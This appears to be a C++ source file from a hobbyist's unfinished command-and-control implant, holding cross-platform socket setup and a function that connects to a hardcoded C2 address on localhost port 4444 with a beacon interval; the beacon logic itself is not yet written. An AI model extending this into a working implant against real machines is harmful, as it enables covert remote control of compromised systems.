#ifdef _WIN32
    #include <winsock2.h>
    #include <ws2tcpip.h> //windows inet_pton()
#else
    #include <arpa/inet.h>
    #include <sys/socket.h>
    #include <unistd.h>
#endif


#include <cstdio> //printf() in cpp
#include <cstring> //memset() in cpp
#include "net.h"

// -----config ------
//right now the following is hardoded sha soooo----------------------------------
static const char*  C2_HOST = "127.0.0.1";
static const uint16_t C2_PORT = 4444;
static const int BEACON_SLEEP = 5;
//-------------------------------------------------------------------------------

//platform init
//on windows you must call WSAStartup before any socket call.
//on Linux/macos, nothing is needed - sockets are just file descriptors
//returns false if init fails
bool platform_init() {
    #ifdef _WIN32
    WSADATA wsa;
    //WSAStartup(version, &wsadata)
    //MAKEWORD(2,2) requires winstock 2.2 the standard since windows 98
    //returns 0 if successful, an error code if it fails

    int err = WSAStartup(MAKEWORD(2,2), &wsa);
    if (err != 0)
    {
        printf("WSAStartup failed: %d\n", err);
        return false;

    }
    #endif
        return true; //for linux: Nothing to do
}

//platform socket close---------------------------------------
void platform_close_socket(socket_t sock){
    #ifdef _WIN32
        closesocket(sock);
    #else
        close(sock);
    #endif
    }

//platform sleep -------------------------------------------------------
void platform_sleep(int seconds){
    #ifdef _WIN32
        Sleep(seconds * 1000);
    #else
        sleep(seconds);
    #endif
}

//Connect to the c2 ---------------------------------------------------------------
//Creates a TCP socket and connects to the c2 server
//Retruns the socket on success, INVALID_SOCK on failure

socket_t connect_to_c2(){
    //AF_INET for ipv4 addresses
    //SOCK_STREAM for TCP connections
    //0 lets the os pick the protocol

    socket_t sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCK)
    {
        printf("[!] socket() failed!\n");
        return INVALID_SOCK;
    }
    
    //sockaddr_in is the structure for IPv4
    //memset fills the struct with zeros to clear out garbage memory
    
    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));

    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(C2_PORT);

    //inet_pton converts string "127.0.0.1" into 4 byte binary representation
    //AF_INET tells it to parse to ipv4
    //returns 1 if the ip is connected to successfully and -1 if the ip is invalid
    if (inet_pton(AF_INET, C2_HOST, &server_addr.sin_addr) != 1)
    {
        printf("[!] inet_pton failed bro invalid or bad ip");
        platform_close_socket(sock);
        return INVALID_SOCK;
    }

    //connect() initiates a 3 way tcp handshake
    //blocks until connected or failed
    //cast to sockaddr* - connect() takes a generic address or struct

    if (connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr)))
    {
        printf("[!] connect() failed - server not up?\n");
        platform_close_socket(sock);
        return INVALID_SOCK;

    }
    printf("[+] connected to %s:%d\n", C2_HOST,C2_PORT);
    return sock;
}
//what remains now is the actual beacon so rn it does basic socket connections using tcp 
